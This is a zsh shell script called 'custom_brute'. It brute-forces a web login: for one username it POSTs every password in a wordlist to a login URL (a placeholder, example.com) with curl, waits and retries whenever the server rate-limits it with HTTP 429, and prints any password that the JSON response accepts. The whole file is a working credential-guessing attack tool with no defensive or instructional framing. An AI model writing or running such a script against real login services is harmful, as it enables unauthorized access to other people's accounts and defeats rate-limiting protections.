#!/usr/bin/env zsh

user=''
passwords=''

while getopts "u:p:" opt; do
	
	case $opt in
	u)
	user="$OPTARG"
	;;
	p)
	passwords="$OPTARG"
	;;
	\?)
	echo "Invalid option -$opt" >&2
	exit 1
	;;
	esac
done

shift $((OPTIND -1))

if [[ -z "$user" || -z "$passwords" ]]; then
	echo "Usage: ./custom_brute -u username -p psswd_list" >&2
	exit 1
fi

echo -n "Starting"
sleep .2
echo -n "."
sleep .2
echo -n "."
sleep .2
echo "."
sleep .2


# brute-forcing

i=1
total=$(wc -l < "$passwords")

while IFS= read pass; do

	while true; do
		response=$(curl -s \
			-X POST \
			-d "Username=$user&Password=$pass" \
			-w "\n%{http_code}" \
			"https://example.com" \
	)


		code=$(echo "$response" | tail -n 1)
		code=${code//[^0-9]/}

		if [[ "$code" == "429" ]]; then
			printf "\rSleeping for 200ms..."
			sleep 0.2
			continue;
		fi

		body=$(echo "$response" | head -n -1)
                body=$(echo "$body" | jq -r '.rows[0].row.LoginOK')

		if [[ "$body" == "True" ]]; then
			echo "\nFound"
			echo "Username: $user"
			echo "Password: $pass"
			exit 0
		fi

		break;
	done;

	printf "\rProgress [%d/%d]" "$i" "$total"
	((i++))

done < "$passwords"

echo "\nDone"
